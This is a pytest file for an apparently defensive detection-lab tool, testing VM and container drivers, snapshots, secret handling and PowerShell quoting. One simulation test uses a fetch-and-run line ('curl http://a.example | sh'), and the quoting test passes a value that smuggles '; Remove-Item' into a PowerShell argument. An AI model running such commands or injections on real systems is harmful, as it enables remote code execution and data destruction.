from __future__ import annotations

import os
import signal
import socket
import sys
import threading
from pathlib import Path

import pytest

from detbench.drivers import DockerDriver, HyperVDriver, LimaDriver, LocalMockDriver, QemuDriver
from detbench.drivers.base import resource_name
from detbench.drivers.qemu import talk_to_monitor
from detbench.errors import DetbenchError, DriverError
from detbench.models import LabInstance, LabProfile, LabStatus
from detbench.procs import CommandResult, run_command
from detbench.sensors import build_sensor
from detbench.winguest import RESULT_MARKER, parse_case, ps_quote

LAB_ID = "lab-0123456789"
VM_ENV = {"DETBENCH_VM_USER": "admin", "DETBENCH_VM_PASSWORD": "guest-password"}


def make_lab(**profile) -> LabInstance:
    built = LabProfile.model_validate({"name": "p", **profile})
    return LabInstance(
        lab_id=LAB_ID,
        profile_name="p",
        driver=built.driver,
        os=built.os,
        status=LabStatus.running,
        metadata={"profile": built.model_dump(mode="json")},
    )


def make_driver(kind, tmp_path, runner, env=None, **options):
    ticks = iter(range(0, 1_000_000, 10))
    return kind(tmp_path, env or {}, runner=runner, sleep=lambda s: None, clock=lambda: next(ticks), **options)


def sensor_for(lab: LabInstance):
    return build_sensor(LabProfile.model_validate(lab.metadata["profile"]), {})


class TestDocker:
    @pytest.fixture
    def lab(self) -> LabInstance:
        return make_lab(driver="docker", env={"TOKEN": "hidden-value"}, labels={"team": "de"})

    @pytest.fixture
    def driver(self, tmp_path, runner):
        runner.on("docker inspect", CommandResult(0, "true\n"))
        runner.on("wc -l", CommandResult(0, "0\n"))
        return make_driver(DockerDriver, tmp_path, runner)

    def test_up_labels_the_container_and_hides_env_values(self, driver, runner, lab):
        driver.up(lab)
        call = runner.find("docker run")
        assert "--label detbench.managed=true" in call.line
        assert f"--label detbench.lab_id={LAB_ID}" in call.line
        assert "--label team=de" in call.line
        assert "debian:bookworm-slim" in call.argv
        assert "-e TOKEN" in call.line
        assert "hidden-value" not in call.line
        assert call.env["TOKEN"] == "hidden-value"

    def test_up_mounts_nothing_from_the_host(self, driver, runner, lab):
        driver.up(lab)
        call = runner.find("docker run")
        assert "-v" not in call.argv
        assert "--privileged" not in call.argv

    def test_user_labels_cannot_replace_the_managed_labels(self, driver, runner):
        driver.up(make_lab(driver="docker", labels={"detbench.managed": "false"}))
        assert "detbench.managed=false" not in runner.find("docker run").line

    def test_a_container_that_stops_at_once_is_an_error(self, driver, runner, lab):
        runner.on("docker inspect", CommandResult(0, "false\n")).on("docker logs", CommandResult(0, "bad entry"))
        with pytest.raises(DriverError, match="bad entry"):
            driver.up(lab)

    def test_exec_records_process_events(self, driver, runner, lab):
        driver.up(lab)
        runner.on("docker exec", CommandResult(0, "0\n"))
        runner.on("sh -c id | sort", CommandResult(3, "uid=0", "warn"))
        result = driver.exec(lab, "id | sort", None, sensor_for(lab), "case-x")
        assert result.exit_code == 3
        assert not result.simulated
        assert [event.command_line for event in result.events[:3]] == ["sh -c id | sort", "id", "sort"]
        harness = result.events[0].raw["detbench"]
        assert harness["source"] == "derived-from-command"
        assert (harness["exit_code"], harness["stdout"], harness["stderr"]) == (3, "uid=0", "warn")
        assert {event.correlation_id for event in result.events} == {"case-x"}
        assert result.events[0].user == "root"

    def test_exec_adds_events_from_the_log_in_the_container(self, driver, runner, lab):
        driver.up(lab)
        line = '{"event_type":"file_event","TargetFilename":"/etc/cron.d/x","Image":"/bin/tee"}\nnot json\n'
        runner.on("wc -l", CommandResult(0, "7\n")).on("tail -n +8", CommandResult(0, line))
        result = driver.exec(lab, "id", None, sensor_for(lab))
        observed = [event for event in result.events if event.raw["detbench"]["source"] == "sensor"]
        assert observed[0].target_filename == "/etc/cron.d/x"
        assert observed[0].image == "/bin/tee"
        assert observed[1].event_type == "unparsed"
        assert observed[0].correlation_id == result.correlation_id

    @pytest.mark.parametrize(
        ("stderr", "message", "hint"),
        [
            (
                "permission denied while trying to connect to the docker API at unix:///var/run/docker.sock",
                "no permission",
                "local-mock",
            ),
            ("Cannot connect to the Docker daemon at unix:///x. Is the docker daemon running?", "not running", "Start"),
            ('error gathering device information: no such file "/dev/kvm"', "/dev/kvm", "KVM"),
        ],
    )
    def test_common_failures_say_what_to_do(self, tmp_path, runner, lab, stderr, message, hint):
        driver = make_driver(DockerDriver, tmp_path, runner.on("docker run", CommandResult(1, "", stderr)))
        with pytest.raises(DriverError, match=message) as caught:
            driver.up(lab)
        assert hint in caught.value.hint

    def test_missing_docker(self, tmp_path, runner, lab):
        runner.missing = True
        driver = make_driver(DockerDriver, tmp_path, runner)
        with pytest.raises(DriverError, match="docker is not installed"):
            driver.up(lab)
        assert not driver.doctor().ok

    def test_a_removed_container_is_an_error_and_a_failing_command_is_not(self, driver, runner, lab):
        runner.on("docker exec", CommandResult(1, "", "Error response from daemon: No such container: x"))
        with pytest.raises(DriverError, match="No such container"):
            driver.run_case(lab, "id", "sh", 5)
        runner.on("docker exec", CommandResult(1, "", "grep: nothing"))
        assert driver.run_case(lab, "id", "sh", 5).exit_code == 1

    def test_snapshot_revert_and_nuke(self, driver, runner, lab):
        driver.up(lab)
        driver.snapshot(lab, "clean")
        image = f"detbench-snapshot:{LAB_ID}-clean"
        assert f"docker commit detbench-{LAB_ID} {image}" in runner.lines()
        runner.calls.clear()
        driver.revert(lab, "clean")
        assert runner.lines()[0] == f"docker rm -f -v detbench-{LAB_ID}"
        assert image in runner.lines()[1]
        assert "detbench.managed=true" in runner.lines()[1]
        runner.calls.clear()
        driver.nuke(lab)
        assert runner.lines() == [f"docker rm -f -v detbench-{LAB_ID}", f"docker rmi -f {image}"]

    def test_nuke_accepts_a_container_that_is_gone(self, driver, runner, lab):
        runner.on("docker rm", CommandResult(1, "", "Error: No such container: x"))
        driver.nuke(lab)

    @pytest.mark.parametrize("name", ["", "../x", "a b", "-x", "a\n", "a" * 41])
    def test_bad_snapshot_names(self, driver, lab, name):
        with pytest.raises(DriverError, match="invalid snapshot name"):
            driver.snapshot(lab, name)

    def test_revert_needs_a_known_snapshot(self, driver, runner, lab):
        with pytest.raises(DriverError, match="no snapshot"):
            driver.revert(lab, "other")
        assert not any("docker rm" in line for line in runner.lines())

    def test_windows_container(self, tmp_path, runner):
        key = tmp_path / "key.pub"
        key.write_text("ssh-ed25519 AAAA test")
        lab = make_lab(driver="docker", os="windows", driver_options={"ssh_public_key": str(key), "ssh_key": "k"})
        runner.on("22/tcp", CommandResult(0, "127.0.0.1:41022\n")).on("8006/tcp", CommandResult(0, "127.0.0.1:41806\n"))
        driver = make_driver(DockerDriver, tmp_path, runner)
        driver.up(lab)
        line = runner.find("docker run").line
        assert "--device /dev/kvm" in line and "--cap-add NET_ADMIN" in line and "127.0.0.1::22" in line
        assert lab.metadata["ssh_port"] == 41022
        oem = tmp_path / "docker" / LAB_ID / "oem"
        assert "OpenSSH.Server" in (oem / "install.bat").read_text()
        with pytest.raises(DriverError, match="no snapshots"):
            driver.snapshot(lab, "x")
        driver.nuke(lab)
        assert not oem.exists()

    def test_windows_container_needs_a_key(self, tmp_path, runner):
        driver = make_driver(DockerDriver, tmp_path, runner)
        with pytest.raises(DriverError, match="ssh_public_key"):
            driver.up(make_lab(driver="docker", os="windows"))


class TestHyperV:
    @pytest.fixture
    def lab(self) -> LabInstance:
        return make_lab(driver="hyperv", os="windows", image_or_vm="Lab 'VM'")

    @pytest.fixture
    def driver(self, tmp_path, runner):
        runner.on("'ready'", CommandResult(0, "ready\n")).on("''ready''", CommandResult(0, "ready\n"))
        return make_driver(HyperVDriver, tmp_path, runner, VM_ENV)

    def test_up_takes_a_checkpoint_before_it_starts_the_vm(self, driver, runner, lab):
        driver.up(lab)
        script = runner.calls[0].stdin
        assert script.index("Checkpoint-VM") < script.index("Start-VM")
        assert f"'detbench-{LAB_ID}-origin'" in script
        assert "('Lab ''VM''')" in script

    def test_password_travels_only_in_the_environment(self, driver, runner, lab):
        driver.up(lab)
        for call in runner.calls:
            assert "guest-password" not in call.line
            assert "guest-password" not in (call.stdin or "")
            assert call.env["DETBENCH_VM_PASSWORD"] == "guest-password"

    def test_no_encoded_command_on_the_host(self, driver, runner, lab):
        driver.up(lab)
        assert not any("encoded" in call.line.lower() for call in runner.calls)

    def test_up_needs_a_login(self, tmp_path, runner, lab):
        driver = make_driver(HyperVDriver, tmp_path, runner)
        with pytest.raises(DriverError, match="DETBENCH_VM_USER and DETBENCH_VM_PASSWORD"):
            driver.up(lab)
        assert runner.calls == []

    def test_exec_goes_through_powershell_direct(self, driver, runner, lab):
        payload = RESULT_MARKER + '{"exit_code":5,"stdout":"out","stderr":null}'
        runner.on("$command =", CommandResult(0, f"noise\r\n{payload}\r\n"))
        result = driver.run_case(lab, "whoami /all", "cmd", 30)
        assert result == CommandResult(5, "out", "")
        script = runner.calls[-1].stdin
        assert "Invoke-Command -VMName" in script
        assert "whoami /all" in script

    def test_revert_and_nuke(self, driver, runner, lab):
        driver.snapshot(lab, "clean")
        driver.revert(lab, "clean")
        assert f"'detbench-{LAB_ID}-clean'" in runner.find("Restore-VMSnapshot").stdin
        runner.calls.clear()
        driver.nuke(lab)
        script = runner.calls[0].stdin
        assert script.index("if ($origin)") < script.index("Stop-VM") < script.index("Restore-VMSnapshot")
        assert f"'detbench-{LAB_ID}-*'" in script

    def test_the_origin_checkpoint_is_reserved(self, driver, lab):
        with pytest.raises(DriverError, match="reserved"):
            driver.snapshot(lab, "origin")

    def test_wrong_guest_password_stops_at_once(self, tmp_path, runner, lab):
        runner.on("Invoke-Command", CommandResult(1, "", "The credential is invalid."))
        driver = make_driver(HyperVDriver, tmp_path, runner, VM_ENV)
        with pytest.raises(DriverError, match="refused the login"):
            driver.up(lab)
        assert len(runner.calls) == 2

    def test_missing_permission(self, tmp_path, runner, lab):
        runner.on(
            "Checkpoint-VM", CommandResult(1, "", "You do not have the required permission to complete this task")
        )
        driver = make_driver(HyperVDriver, tmp_path, runner, VM_ENV)
        with pytest.raises(DriverError) as caught:
            driver.up(lab)
        assert "Hyper-V Administrators" in caught.value.hint

    def test_one_vm_is_one_resource(self, driver):
        profile = LabProfile(name="a", os="windows", driver="hyperv", image_or_vm="VM1")
        assert driver.exclusive_resource(profile) == "vm1"


class TestQemu:
    @pytest.fixture
    def base(self, tmp_path) -> Path:
        path = tmp_path / "base.qcow2"
        path.write_bytes(b"base")
        return path

    @pytest.fixture
    def lab(self, base) -> LabInstance:
        return make_lab(driver="qemu", image_or_vm=str(base), driver_options={"ssh_user": "root", "ssh_key": "/k"})

    @pytest.fixture
    def monitor(self) -> list[str]:
        return []

    @pytest.fixture
    def killed(self) -> list[tuple[int, int]]:
        return []

    @pytest.fixture
    def driver(self, tmp_path, runner, monitor, killed):
        def talk(path: Path, command: str) -> str:
            monitor.append(command)
            return "Error: no block device" if command.endswith("broken") else ""

        return make_driver(
            QemuDriver,
            tmp_path / "state",
            runner,
            monitor=talk,
            kill=lambda pid, number: killed.append((pid, number)),
            pick_port=lambda: 40022,
        )

    def test_up_creates_an_overlay_and_leaves_the_base_alone(self, driver, runner, lab, base):
        driver.up(lab)
        overlay = lab.metadata["overlay"]
        assert runner.calls[0].line == f"qemu-img create -f qcow2 -b {base} -F qcow2 {overlay}"
        system = runner.calls[1]
        assert system.argv[0].startswith("qemu-system-")
        assert f"file={overlay}" in system.line
        assert str(base) not in system.line
        assert "hostfwd=tcp:127.0.0.1:40022-:22" in system.line
        driver.nuke(lab)

    def test_exec_and_scripts_use_ssh(self, driver, runner, lab):
        driver.up(lab)
        driver.run_case(lab, "echo 'a b'", "bash", 9)
        assert runner.calls[-1].argv[-1] == "bash -c 'echo '\"'\"'a b'\"'\"''"
        assert "-p 40022 root@127.0.0.1" in runner.calls[-1].line
        driver.run_script(lab, "id")
        assert (runner.calls[-1].argv[-1], runner.calls[-1].stdin) == ("sh -s", "id")
        driver.nuke(lab)

    def test_snapshots_use_the_monitor(self, driver, monitor, lab):
        driver.up(lab)
        driver.snapshot(lab, "clean")
        driver.revert(lab, "clean")
        assert monitor == ["savevm clean", "loadvm clean"]
        driver.snapshot(lab, "pre-error")
        with pytest.raises(DriverError, match="refused savevm"):
            driver.snapshot(lab, "broken")
        with pytest.raises(DriverError, match="no snapshot"):
            driver.revert(lab, "other")
        driver.nuke(lab)

    def test_nuke_stops_only_our_process_and_deletes_the_overlay(self, driver, runner, lab, killed, base):
        driver.up(lab)
        lab_dir = Path(lab.metadata["overlay"]).parent
        (lab_dir / "qemu.pid").write_text("4242\n")
        answers = iter([CommandResult(0, f"qemu -name {resource_name(lab)}"), CommandResult(1)])
        runner.on("ps -p 4242", lambda call: next(answers))
        driver.nuke(lab)
        assert killed == [(4242, signal.SIGTERM)]
        assert not lab_dir.exists()
        assert not Path(lab.metadata["socket_dir"]).exists()
        assert base.exists()

    def test_nuke_never_kills_a_reused_pid(self, driver, runner, lab, killed):
        driver.up(lab)
        (Path(lab.metadata["overlay"]).parent / "qemu.pid").write_text("4242")
        runner.on("ps -p 4242", CommandResult(0, "/usr/bin/editor"))
        driver.nuke(lab)
        assert killed == []

    def test_missing_base_image(self, driver, runner):
        with pytest.raises(DriverError, match="base image not found"):
            driver.up(make_lab(driver="qemu", image_or_vm="/no/such.qcow2"))
        assert runner.calls == []

    def test_boot_timeout(self, driver, runner, lab):
        runner.on("ssh ", CommandResult(255, "", "refused"))
        with pytest.raises(DriverError, match="was not ready"):
            driver.up(lab)
        driver.nuke(lab)


class TestLima:
    @pytest.fixture
    def lab(self) -> LabInstance:
        return make_lab(driver="lima", driver_options={"vm_type": "qemu", "cpus": 2})

    @pytest.fixture
    def driver(self, tmp_path, runner):
        return make_driver(LimaDriver, tmp_path, runner)

    def test_lifecycle(self, driver, runner, lab):
        name = f"detbench-{LAB_ID}"
        driver.up(lab)
        driver.run_case(lab, "id; ls", "bash", 5)
        driver.run_script(lab, "id")
        driver.snapshot(lab, "clean")
        driver.revert(lab, "clean")
        driver.nuke(lab)
        assert runner.lines() == [
            f"limactl start --name={name} --tty=false --mount-none --cpus=2 --vm-type=qemu template:ubuntu-lts",
            f"limactl shell --workdir / {name} bash -c id; ls",
            f"limactl shell --workdir / {name} sudo sh -s",
            f"limactl snapshot create {name} --tag clean",
            f"limactl snapshot apply {name} --tag clean",
            f"limactl delete --force {name}",
        ]

    def test_snapshots_that_the_vm_type_lacks(self, driver, runner, lab):
        runner.on("snapshot create", CommandResult(1, "", "level=fatal msg=unimplemented"))
        with pytest.raises(DriverError, match="has no snapshots") as caught:
            driver.snapshot(lab, "x")
        assert "vm_type" in caught.value.hint

    def test_doctor(self, driver, runner):
        runner.on("--version", CommandResult(0, "limactl version 2.0.0\n"))
        assert driver.doctor().detail == "limactl version 2.0.0"


class TestLocalMock:
    def driver(self, tmp_path, runner=run_command):
        return make_driver(LocalMockDriver, tmp_path, runner)

    def test_simulation_runs_nothing(self, tmp_path, runner):
        driver, lab = self.driver(tmp_path, runner), make_lab()
        driver.identify(driver.up(lab))
        result = driver.exec(lab, "curl http://a.example | sh", None, sensor_for(lab))
        assert runner.calls == []
        assert result.simulated
        assert any(event.event_type == "network_connection" for event in result.events)
        assert {event.raw["detbench"]["source"] for event in result.events} == {"simulated"}

    def test_windows_simulation_works_on_any_host(self, tmp_path, runner):
        driver, lab = self.driver(tmp_path, runner), make_lab(os="windows")
        driver.up(lab)
        result = driver.exec(lab, "whoami /all", None, sensor_for(lab))
        assert result.events[-1].image == r"C:\Windows\System32\whoami.exe"

    @pytest.mark.skipif(sys.platform == "win32", reason="runs a POSIX shell")
    def test_real_execution_in_a_separate_folder(self, tmp_path, monkeypatch):
        monkeypatch.setenv("SECRET_FROM_HOST", "leak")
        driver, lab = self.driver(tmp_path), make_lab(driver_options={"mode": "execute"}, env={"GIVEN": "yes"})
        driver.identify(driver.up(lab))
        assert lab.metadata["hostname"]
        result = driver.exec(lab, 'echo "$HOME|$SECRET_FROM_HOST|$GIVEN" > a; cat a; exit 4', None, sensor_for(lab))
        assert not result.simulated
        assert result.exit_code == 4
        assert result.stdout.strip() == f"{lab.metadata['sandbox']}||yes"
        assert (Path(lab.metadata["sandbox"]) / "a").exists()

    @pytest.mark.skipif(sys.platform == "win32", reason="runs a POSIX shell")
    def test_real_snapshot_revert_and_nuke(self, tmp_path):
        driver, lab = self.driver(tmp_path), make_lab(driver_options={"mode": "execute"})
        driver.up(lab)
        driver.run_case(lab, "echo one > a; ln -s /etc outside", "sh", 5)
        driver.snapshot(lab, "clean")
        driver.run_case(lab, "echo two > a; touch b", "sh", 5)
        driver.revert(lab, "clean")
        work = Path(lab.metadata["sandbox"])
        assert (work / "a").read_text() == "one\n"
        assert not (work / "b").exists()
        driver.nuke(lab)
        assert not work.parent.exists()
        assert os.path.isdir("/etc")

    @pytest.mark.skipif(sys.platform == "win32", reason="runs a POSIX shell")
    def test_real_timeout(self, tmp_path):
        driver, lab = self.driver(tmp_path), make_lab(driver_options={"mode": "execute"})
        driver.up(lab)
        result = driver.exec(lab, "exec sleep 5", None, sensor_for(lab), timeout=0.2)
        assert result.timed_out
        assert result.exit_code == 124

    @pytest.mark.skipif(sys.platform == "win32", reason="needs a non-Windows host")
    def test_other_os_cannot_be_executed(self, tmp_path):
        with pytest.raises(DriverError, match="cannot execute windows"):
            self.driver(tmp_path).up(make_lab(os="windows", driver_options={"mode": "execute"}))

    def test_unknown_mode(self, tmp_path):
        with pytest.raises(DriverError, match="unknown local-mock mode"):
            self.driver(tmp_path).up(make_lab(driver_options={"mode": "real"}))

    def test_exec_needs_a_running_lab(self, tmp_path):
        lab = make_lab()
        lab.status = LabStatus.error
        with pytest.raises(DetbenchError, match="not running"):
            self.driver(tmp_path).exec(lab, "id", None, sensor_for(lab))


def test_ps_quote_keeps_text_inside_the_string():
    assert ps_quote("a'b") == "('a''b')"
    assert ps_quote("x\u2019; Remove-Item") == "('x'+[char]8217+'; Remove-Item')"
    assert ps_quote("\U0001f600") == "(''+[char]55357+''+[char]56832+'')"


def test_guest_without_a_result_is_a_failure():
    result = parse_case(CommandResult(0, "nothing useful", ""))
    assert result.exit_code == 1
    assert "no result" in result.stderr


def test_qemu_monitor_protocol():
    received = []
    with socket.create_server(("127.0.0.1", 0)) as server:

        def serve():
            connection, _ = server.accept()
            with connection:
                connection.sendall(b"QEMU 9.0 monitor\r\n(qe")
                connection.sendall(b"mu) ")
                received.append(connection.recv(100))
                connection.sendall(b"savevm a\r\nError: no device\r\n(qemu) ")

        thread = threading.Thread(target=serve)
        thread.start()
        with socket.create_connection(server.getsockname()) as client:
            output = talk_to_monitor(client, "savevm a")
        thread.join()
    assert received == [b"savevm a\n"]
    assert output == "savevm a\r\nError: no device\r\n"
